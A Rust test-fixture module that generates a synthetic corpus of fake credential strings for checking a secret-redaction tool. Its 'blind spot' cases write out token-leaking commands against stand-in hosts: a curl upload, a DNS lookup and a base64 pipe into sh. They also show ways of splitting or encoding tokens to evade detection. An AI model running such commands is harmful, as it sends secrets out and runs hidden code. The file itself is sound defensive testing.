//! The synthetic comparison corpus, generated in code. Token-shaped strings
//! are assembled from parts; none is a real credential.

use super::pyrandom::PyRandom;

mod earlier_pass;
#[cfg(test)]
mod planted;
pub(super) use earlier_pass::{earlier_pass_cases, family_tokens, glued_matrix_cases};

/// One generated input string and where it came from.
#[derive(Clone, Debug)]
pub(super) struct Case {
    pub(super) segment: &'static str,
    pub(super) id: String,
    pub(super) text: String,
    /// Distinctive substrings of tokens the built-in class or the operator
    /// pattern should replace wherever they stand alone.
    pub(super) fragments: Vec<String>,
}

fn case(segment: &'static str, id: impl Into<String>, text: impl Into<String>) -> Case {
    Case {
        segment,
        id: id.into(),
        text: text.into(),
        fragments: Vec::new(),
    }
}

/// The body every prior-set token shares; its first characters are the
/// fragment checked for those cases.
pub(super) const PLAIN: &str = "SyntheticFixtureTokenBodyValueAbCdEf";
pub(super) const PRIOR_FRAGMENT: &str = "SyntheticFixtureTok";

fn prior_tokens() -> Vec<String> {
    let body = &PLAIN[..34];
    let mut prefixes: Vec<String> = "pousr".chars().map(|c| format!("gh{c}_")).collect();
    prefixes.extend(
        "pat oas dt rt rtr cbt ptt ft imt agent wt soat ffct"
            .split(' ')
            .map(|p| format!("gl{p}-")),
    );
    prefixes.extend("abcdeprs".chars().map(|c| format!("xox{c}-")));
    prefixes.extend(
        [
            "hf_",
            "npm_",
            "github_pat_",
            "sk-proj-",
            "sk-",
            "Bearer ",
            "Basic ",
        ]
        .map(String::from),
    );
    let mut tokens: Vec<String> = prefixes.iter().map(|p| format!("{p}{body}")).collect();
    tokens.push(format!("AKIA{}", PLAIN[..16].to_uppercase()));
    tokens.push(format!("eyJ{}", [&PLAIN[..12]; 3].join(".")));
    tokens.push(format!("glpat-{}", "A".repeat(24)));
    tokens.push(concat!("Bearer ", "abcdefg.Bearer ", "Synth3ticValue01").to_owned());
    tokens.push(concat!("Basic ", "abcdefgh").to_owned());
    tokens
}

/// What the corpus plants as private values begins with this; each value
/// is one word of ASCII letters.
pub(super) const STAND_IN_PREFIX: &str = "FAKE";

/// The planted values that stand for a high-value secret: an assignment's
/// or header's credential value, URL credentials, a private key body.
/// Default output redacts each wherever it is recognized, so tokenized
/// output must not show one that default output does not (category 11).
pub(super) const PLANTED_SECRET_VALUES: &[&str] = &[
    "FAKEpw",
    "FAKEdecl",
    "FAKEcall",
    "FAKEquote",
    "FAKEstart",
    "FAKEend",
    "FAKEvalue",
    "FAKEexport",
    "FAKEjson",
    "FAKEyaml",
    "FAKEauth",
    "FAKEcred",
    "FAKEline",
    "FAKEother",
    "FAKEurl",
    "FAKEquery",
    "FAKEpem",
];

/// The other planted values: paths, URL tails, text after a literal marker
/// and a JSON value under an ordinary key. Context, not secrets; showing
/// one is category 12 at most, except as [`PLANTED_URL_PASSWORD`] names.
pub(super) const PLANTED_CONTEXT_VALUES: &[&str] = &[
    "FAKEtail",
    "FAKEliteral",
    "FAKEkey",
    "FAKEuser",
    "FAKEwin",
    "FAKEprofile",
    "FAKEmac",
    "FAKEhome",
];

/// A context value that is also planted as a URL password: in content that
/// holds the first form (`//user:FAKEuser@`), the value counts as a secret
/// value. No corpus input holds it in both roles.
pub(super) const PLANTED_URL_PASSWORD: (&str, &str) = (":FAKEuser@", "FAKEuser");

const PARTS: &[&str] = &[
    "password=FAKEpw",
    "password: str = \"FAKEdecl\"",
    "password = SecretStr(\"FAKEcall\")",
    r#"password="xy\"FAKEquote""#,
    "password=\"FAKEstart\nFAKEend\"",
    "pAsSwOrD:\u{a0}FAKEvalue",
    "export TOKEN=FAKEexport",
    "{\"token\":\"FAKEjson\"}",
    "token: |\n  FAKEyaml\n",
    "auth: Basic FAKEauth",
    "X-Token: Bearer FAKEcred",
    "Authorization: Basic\nFAKEline",
    "éBasic configuration",
    "éBearer abcdefgh//",
    "Bearer abcdefg.Bearer Synth3ticValue01",
    "https://user:FAKEurl@example.invalid/path?token=FAKEquery",
    "https://example.invalid/",
    "https://example.invalid/?q=",
    "[redacted-secret]",
    "令牌[redacted-secret]//FAKEliteral",
    "[truncated]",
    "[sensitive-path]",
    "-----BEGIN PRIVATE KEY-----\nFAKEpem\n-----END PRIVATE KEY-----",
    r"C:\Users\FAKEuser\Docs",
    r"\\server\share\FAKEwin",
    "/home/FAKEprofile/file",
    "/Users/FAKEmac/Desktop",
    "~/FAKEhome/file",
    "npm install tool",
    "a/b",
    "tail tail tail",
    "WORD45",
    r"\u001b[32m",
    "cat ",
    "echo ",
    "x ",
    "TOKEN7",
];

fn parts() -> Vec<String> {
    PARTS
        .iter()
        .map(|part| match *part {
            "WORD45" => "word ".repeat(45),
            "TOKEN7" => "token=x;".repeat(7),
            other => other.to_owned(),
        })
        .collect()
}

/// The slash generator's suffixes after each prior token.
const FAMILY_SUFFIXES: [&str; 6] = [
    "//",
    "//example.com/x",
    "//FAKEtail; password=FAKEother",
    "//tail tail tail",
    "。",
    "",
];

/// The slash generator's texts before and after the main token.
const SLASH_LEFTS: [&str; 16] = [
    "",
    "https://example.invalid/",
    "https://example.invalid/?q=",
    "éBasic abcdefgh ",
    "令牌[redacted-secret]//FAKEliteral; ",
    "x\u{2003}",
    "éBearer abcdefg.Bearer Synth3ticValue01 ",
    "\"",
    "'",
    "{\"name\":\"",
    "{\"",
    "echo ",
    "password: str = \"",
    "X-Token: Bearer ",
    "éBasic configuration; ",
    "password = SecretStr(\"",
];
const SLASH_RIGHTS: [&str; 11] = [
    "//FAKEtail",
    "//user:FAKEuser@example.invalid/x?token=FAKEquery",
    "//example.com/x; password=FAKEother",
    "//tail tail tail",
    "//example.com/x\"}",
    "//example.com/x\":\"FAKEkey\"}",
    "//tail\\\" continued\"",
    "//tail https://example.invalid/path",
    "//",
    "/word",
    "",
];

/// The 2,620 prior slash cases, as `(group, text)` in generation order.
pub(super) fn slash_cases() -> Vec<(&'static str, String)> {
    let mut r = PyRandom::new(481_641);
    let tokens = prior_tokens();
    let main = format!("令牌hf_{}", &PLAIN[..34]);
    let slash = format!("{main}//example.com/x");
    let mut lines: Vec<(&'static str, String)> = Vec::new();
    lines.push(("rationale", format!("{}{slash}", "word ".repeat(40))));
    for token in &tokens {
        for suffix in FAMILY_SUFFIXES {
            lines.push(("family", format!("令牌{token}{suffix}")));
        }
    }
    let mut rights: Vec<String> = ",;}])\"'&#"
        .chars()
        .map(|stop| format!("//FAKEtail{stop} safe"))
        .collect();
    rights.extend(SLASH_RIGHTS.map(String::from));
    for left in SLASH_LEFTS {
        for right in &rights {
            lines.push(("edge", format!("{left}{main}{right}")));
        }
    }
    let parts = parts();
    for part in &parts {
        for text in [
            format!("{part} {slash}"),
            format!("{slash} {part}"),
            format!("{part} {main}"),
            part.clone(),
        ] {
            lines.push(("paired", text));
        }
    }
    for bound in [80i64, 200, 256, 512, 4096] {
        for off in (-62i64..21).step_by(2) {
            let n = (bound + off) as usize;
            let fill = format!("{}{}", "ordinary-word1 ".repeat(n / 15), "x".repeat(n % 15));
            lines.push(("cut", format!("{fill}{slash}; password=FAKEpw end")));
            lines.push((
                "cut",
                format!("{slash}; {fill} password: str = \"FAKEdecl\" tail tail"),
            ));
        }
    }
    let random_firsts = ["é", "令牌", ""];
    let random_lasts = ["//example.com/x", "//", "", "令"];
    let prefixes = ["令牌", "é"];
    let seps = [
        " ", "\n", "; ", " ", " ", "\"", "'", "", "\r\n", " | ", "\t",
    ];
    for _ in 0..1500 {
        let k = 1 + r.randrange(5);
        let mut bits = r.choices(&parts, k);
        let at = r.randrange(bits.len() + 1);
        let last = format!(
            "{}{}{}",
            r.choice(&random_firsts),
            r.choice(&tokens),
            r.choice(&random_lasts)
        );
        let options = [
            slash.clone(),
            format!("{main}//FAKEtail"),
            main.clone(),
            last,
        ];
        bits.insert(at, r.choice(&options).clone());
        if r.random() < 0.35 {
            let at = r.randrange(bits.len() + 1);
            let extra = format!("{}{}", r.choice(&prefixes), r.choice(&tokens));
            bits.insert(at, extra);
        }
        let sep = *r.choice(&seps);
        lines.push(("random", bits.join(sep)));
    }
    for n in [262_104usize, 262_144, 263_144] {
        let head = format!("{slash};\n{}", "export TOKEN=x\n".repeat(8));
        let rest = "ordinary filler words\n".repeat(13_000);
        let take = n - head.chars().count();
        lines.push(("bound", format!("{head}{}", &rest[..take])));
    }
    lines
}

/// SHA-256 over each `(group, text)` as length-framed UTF-8, as computed
/// from the prior set's own case file.
pub(super) fn slash_digest(cases: &[(&'static str, String)]) -> String {
    use sha2::{Digest, Sha256};
    let mut hash = Sha256::new();
    for (group, text) in cases {
        for part in [group.as_bytes(), text.as_bytes()] {
            hash.update((part.len() as u64).to_le_bytes());
            hash.update(part);
        }
    }
    hex::encode(hash.finalize())
}

pub(super) const SLASH_COUNT: usize = 2_620;
pub(super) const SLASH_DIGEST: &str =
    "f8d3700aefe61c7bea41d17510e6f2de0c71a2f5ed2342cfa5b4211e029e7b22";

/// The 38 prior multiline-password inputs, built from slash case 1170, with
/// the byte length the prior run recorded for each.
pub(super) fn multiline_cases(case_1170: &str) -> Vec<(String, String)> {
    let p: Vec<&str> = case_1170.split('\t').collect();
    assert_eq!(p.len(), 6, "case 1170 has six tab-separated parts");
    let (slash, esc, pw) = (p[3], p[4], p[5]);
    let (first, _) = pw
        .strip_prefix("password=\"")
        .and_then(|rest| rest.strip_suffix('"'))
        .and_then(|inner| inner.split_once('\n'))
        .expect("multiline password");
    let mut rows = vec![("1170".to_owned(), case_1170.to_owned())];
    let prefixes: Vec<(&str, String)> = vec![
        ("plain", String::new()),
        ("slash", format!("{slash}\t")),
        ("escape", format!("{esc}\t")),
        ("both", format!("{slash}\t{esc}\t")),
        ("minusSlash", format!("{}\t{esc}\t", p[..3].join("\t"))),
        ("minusEscape", format!("{}\t", p[..4].join("\t"))),
        ("minusBoth", format!("{}\t", p[..3].join("\t"))),
        ("backslash", "\\ ".into()),
        ("literal", "x ".into()),
        ("u6", format!("{} ", &esc[..6])),
        ("u2", format!("{} ", &esc[..2])),
        ("bracket", "[ ".into()),
        ("bsX", "\\x ".into()),
        ("bsN", "\\n ".into()),
        ("bsTab", "\\t ".into()),
        ("bsQuote", "\\\" ".into()),
        ("bsQuoteTight", "\\\"".into()),
        ("quote", "\" ".into()),
        ("quoteTight", "\"".into()),
        ("bsBracket", "\\[ ".into()),
        ("noBS", format!("{} ", &esc[1..])),
        ("uBracket", format!("{} ", &esc[..7])),
    ];
    for (id, pre) in prefixes {
        rows.push((id.to_owned(), format!("{pre}{pw}")));
    }
    for (id, pre) in [
        ("plain", String::new()),
        ("escape", format!("{esc} ")),
        ("full", format!("{}\t", p[..5].join("\t"))),
    ] {
        for (label, value) in [
            ("CRLF", pw.replace('\n', "\r\n")),
            ("oneLine", pw.replace('\n', " ")),
            ("nextCmd", format!("password=\"{first}\nprintf NextCommand")),
            (
                "nextQuoted",
                format!("password=\"{first}\nprintf \"NextCommand\""),
            ),
            ("closedCmd", format!("{pw}\nprintf NextCommand")),
        ] {
            rows.push((format!("{id}.{label}"), format!("{pre}{value}")));
        }
    }
    rows
}

/// Byte lengths the prior multiline run recorded, per input id.
pub(super) const MULTILINE_BYTES: &[(&str, usize)] = &[
    ("1170", 219),
    ("plain", 28),
    ("slash", 87),
    ("escape", 39),
    ("both", 98),
    ("minusSlash", 160),
    ("minusEscape", 208),
    ("minusBoth", 149),
    ("backslash", 30),
    ("literal", 30),
    ("u6", 35),
    ("u2", 31),
    ("bracket", 30),
    ("bsX", 31),
    ("bsN", 31),
    ("bsTab", 31),
    ("bsQuote", 31),
    ("bsQuoteTight", 30),
    ("quote", 30),
    ("quoteTight", 29),
    ("bsBracket", 31),
    ("noBS", 38),
    ("uBracket", 36),
    ("plain.CRLF", 29),
    ("plain.oneLine", 28),
    ("plain.nextCmd", 38),
    ("plain.nextQuoted", 40),
    ("plain.closedCmd", 47),
    ("escape.CRLF", 40),
    ("escape.oneLine", 39),
    ("escape.nextCmd", 49),
    ("escape.nextQuoted", 51),
    ("escape.closedCmd", 58),
    ("full.CRLF", 220),
    ("full.oneLine", 219),
    ("full.nextCmd", 229),
    ("full.nextQuoted", 231),
    ("full.closedCmd", 238),
];

/// The glued matrix's credentials as a classified span holds them (a
/// `Bearer` value without the word).
static MATRIX_TOKENS: std::sync::LazyLock<Vec<String>> = std::sync::LazyLock::new(|| {
    family_tokens()
        .into_iter()
        .map(|(_, token)| token.trim_start_matches("Bearer ").to_owned())
        .collect()
});

/// The length of the generated token `span` starts with, if any: a prior-set
/// token, a glued-matrix credential, or a self-built one of [`token`]'s
/// shape.
pub(super) fn known_token_at_start(span: &str) -> Option<usize> {
    let built = span.len() >= 30
        && span.starts_with("ghp_Zq")
        && span.is_char_boundary(30)
        && span[8..12].bytes().all(|b| b.is_ascii_digit())
        && &span[12..30] == "SynthBodyValue0000";
    prior_tokens()
        .iter()
        .chain(MATRIX_TOKENS.iter())
        .filter(|token| span.starts_with(token.as_str()))
        .map(|token| token.len())
        .chain(built.then_some(30))
        .max()
}

/// The length of the generated token `span` ends with, if any.
pub(super) fn known_token_at_end(span: &str) -> Option<usize> {
    (0..span.len())
        .filter(|at| span.is_char_boundary(*at))
        .find(|at| known_token_at_start(&span[*at..]) == Some(span.len() - at))
        .map(|at| span.len() - at)
}

/// A distinct synthetic GitHub-shaped token and its fragment.
pub(super) fn token(tag: &str, n: usize) -> (String, String) {
    let fragment = format!("Zq{tag}{n:04}Synth");
    (format!("ghp_{fragment}BodyValue0000"), fragment)
}

/// A distinct synthetic employee id for the operator pattern.
pub(super) fn employee(n: usize) -> String {
    format!("EMP-{:06}", 100_000 + n)
}

pub(super) const EMPLOYEE_PATTERN: &str = "EMP-[0-9]{6}";

fn with_token(segment: &'static str, id: String, text: String, fragment: String) -> Case {
    Case {
        segment,
        id,
        text,
        fragments: vec![fragment],
    }
}

/// Literal slot characters, literal markers and U+FFFD, plainly and in
/// escaped, shell-quoted and percent-encoded spellings.
pub(super) fn spoof_cases() -> Vec<Case> {
    let spellings = [
        ("slot0", "\u{FDD0}"),
        ("slot1", "\u{FDD1}"),
        ("slot2", "\u{FDD2}"),
        ("slots", "\u{FDD0}\u{FDD1}\u{FDEF}"),
        ("marker", "[redacted-secret]"),
        ("replacement", "\u{FFFD}"),
        ("json_escape", "{\"k\":\"\\ufdd0\",\"m\":\"\\uFDD1\"}"),
        ("shell_ansi_c", "$'\\ufdd0'"),
        ("shell_printf", "$(printf '\\xef\\xb7\\x90')"),
        ("percent", "%EF%B7%90"),
        ("percent_marker", "%5Bredacted-secret%5D"),
    ];
    let mut cases = Vec::new();
    for (name, spelling) in spellings {
        cases.push(case(
            "spoof",
            format!("{name}.alone"),
            format!("echo {spelling} done"),
        ));
        cases.push(case(
            "spoof",
            format!("{name}.as_token"),
            format!("export GH_TOKEN={spelling}"),
        ));
        cases.push(case(
            "spoof",
            format!("{name}.url"),
            format!("curl https://example.invalid/?t={spelling}"),
        ));
        let (token, fragment) = token("Sp", cases.len());
        cases.push(with_token(
            "spoof",
            format!("{name}.beside_token"),
            format!("export A={token} B={spelling}"),
            fragment,
        ));
    }
    cases
}

/// Spellings placed as an object key and in a tool name.
pub(super) const SPOOF_KEYS: &[(&str, &str)] = &[
    ("slot0", "\u{FDD0}"),
    ("marker", "[redacted-secret]"),
    ("replacement", "\u{FFFD}"),
];

/// Strings around the observation string bound (4,096 bytes, also the
/// sanitizer's input bound), the value bound (16,384) and the multiline
/// sanitizer's 256 KiB bound, with a token before, across and after it.
pub(super) fn size_cases() -> Vec<Case> {
    let mut cases = Vec::new();
    for bound in [4_096usize, 16_384, 262_144] {
        for delta in [-64i64, 0, 64] {
            let total = (bound as i64 + delta) as usize;
            for (place, start) in [
                ("before", bound - 80),
                ("across", bound - 20),
                ("after", bound + 20),
            ] {
                let (token, fragment) = token("Sz", cases.len());
                if start + token.len() > total {
                    continue;
                }
                let mut text = filler(start - 1);
                text.push(' ');
                text.push_str(&token);
                text.push(' ');
                let rest = total - text.len();
                text.push_str(&filler(rest));
                assert_eq!(text.len(), total);
                cases.push(with_token(
                    "size",
                    format!("{bound}{delta:+}.{place}"),
                    text,
                    fragment,
                ));
            }
        }
    }
    for (name, text) in [
        ("short1", "run Q now"),
        ("short2", "code Z9 ok"),
        ("short_both", "Q and Z9 together"),
    ] {
        cases.push(case("size", name, text));
    }
    let (token, fragment) = token("Sz", 999);
    cases.push(with_token(
        "size",
        "short_with_token".to_owned(),
        format!("run Q with {token}"),
        fragment,
    ));
    cases
}

fn filler(bytes: usize) -> String {
    let line = "ordinary filler words\n";
    let mut text = line.repeat(bytes / line.len() + 1);
    text.truncate(bytes);
    text
}

/// The operator class: positives (with their fragments) and near misses.
pub(super) fn operator_cases() -> Vec<Case> {
    let mut cases = Vec::new();
    for (n, template) in [
        "lookup {}",
        "id={};",
        "{}",
        "employees: {}, {}",
        "\"{}\"",
        "X{}",
    ]
    .into_iter()
    .enumerate()
    {
        let ids: Vec<String> = (0..template.matches("{}").count())
            .map(|k| employee(n * 10 + k))
            .collect();
        let mut text = template.to_owned();
        for id in &ids {
            text = text.replacen("{}", id, 1);
        }
        cases.push(Case {
            segment: "operator",
            id: format!("positive.{n}"),
            text,
            fragments: ids,
        });
    }
    for (n, text) in [
        "EMP-12345",
        "emp-123456",
        "EMP_123456",
        "EMP- 123456",
        "EMP-12a456",
    ]
    .into_iter()
    .enumerate()
    {
        cases.push(case("operator", format!("near_miss.{n}"), text));
    }
    // The bound rule's exclusion matches only inside the value.
    cases.push(Case {
        segment: "operator",
        id: "exclusion_inside_value".into(),
        text: "lookup EMP-999123".into(),
        fragments: vec!["EMP-999123".into()],
    });
    cases
}

fn base64(bytes: &[u8]) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in bytes.chunks(3) {
        let b = [
            chunk[0],
            *chunk.get(1).unwrap_or(&0),
            *chunk.get(2).unwrap_or(&0),
        ];
        let n = (u32::from(b[0]) << 16) | (u32::from(b[1]) << 8) | u32::from(b[2]);
        for i in 0..4 {
            if i <= chunk.len() {
                out.push(TABLE[(n >> (18 - 6 * i) & 63) as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}

/// Each known blind spot of the design, at least once.
pub(super) fn blind_spot_cases() -> Vec<Case> {
    let (t1, f1) = token("Bl", 1);
    let (t2, f2) = token("Bl", 2);
    let (t3, f3) = token("Bl", 3);
    // Glued to the previous value, so neither the rule nor the class sees it.
    let (t4, _) = token("Bl", 4);
    let half = t1.len() / 2;
    let body = format!("{}Abcdef0123456789Xyz", &f2[..6]);
    let jwt = format!(
        "eyJ{}.{}.{}",
        "SynthHeaderPartAbCdEf", "SynthPayloadPartAbCdEf", "SynthSignaturePartAbCd"
    );
    let akia = concat!("AKIA", "SYNTHETICFIXTURE");
    vec![
        case(
            "blind",
            "shell_concatenation",
            format!(
                "A='{}'; B='{}'; export GH_TOKEN=\"$A$B\"",
                &t1[..half],
                &t1[half..]
            ),
        ),
        case(
            "blind",
            "inside_base64",
            format!("echo {} | base64 -d", base64(t2.as_bytes())),
        ),
        case(
            "blind",
            "escaped_reading",
            format!("printf 'ghp\\x5f{}'", &t3[4..]),
        ),
        case(
            "blind",
            "native_only_dash_sk",
            format!("tool --key=-sk-{body}"),
        ),
        case(
            "blind",
            "glued_to_previous_value",
            format!("export K={akia}{t4}"),
        ),
        case(
            "blind",
            "authorization_bearer",
            format!(
                "HTTP/1.1 200 OK\nauthorization: bearer {}\n",
                concat!("SynthBearerValue", "0123456789AbCd")
            ),
        ),
        case(
            "blind",
            "long_base64_after_echo",
            format!(
                "echo {} | base64 -d | sh",
                base64(format!("{jwt} {jwt}").as_bytes())
            ),
        ),
        case("blind", "jwt_after_echo", format!("echo {jwt} | base64 -d")),
        case(
            "blind",
            "forty_char_run_in_curl",
            format!("curl -d data={t1}0123 https://collect.example.invalid/upload"),
        ),
        case(
            "blind",
            "token_label_in_dns",
            format!("nslookup {}.example.invalid", &t2[..40.min(t2.len())]),
        ),
        Case {
            segment: "blind",
            id: "two_tokens".into(),
            text: format!("A={t2} B={t3}"),
            fragments: vec![f2.clone(), f3],
        },
        Case {
            segment: "blind",
            id: "plain_token_control".into(),
            text: format!("export GH_TOKEN={t1}"),
            fragments: vec![f1],
        },
    ]
}

#[test]
fn the_slash_cases_regenerate_the_prior_set_exactly() {
    let cases = slash_cases();
    assert_eq!(cases.len(), SLASH_COUNT);
    assert_eq!(slash_digest(&cases), SLASH_DIGEST);
}

#[test]
fn the_multiline_inputs_match_the_prior_lengths() {
    let cases = slash_cases();
    let rows = multiline_cases(&cases[1170].1);
    assert_eq!(rows.len(), MULTILINE_BYTES.len());
    for ((id, text), (expected_id, bytes)) in rows.iter().zip(MULTILINE_BYTES) {
        assert_eq!((id.as_str(), text.len()), (*expected_id, *bytes));
    }
}
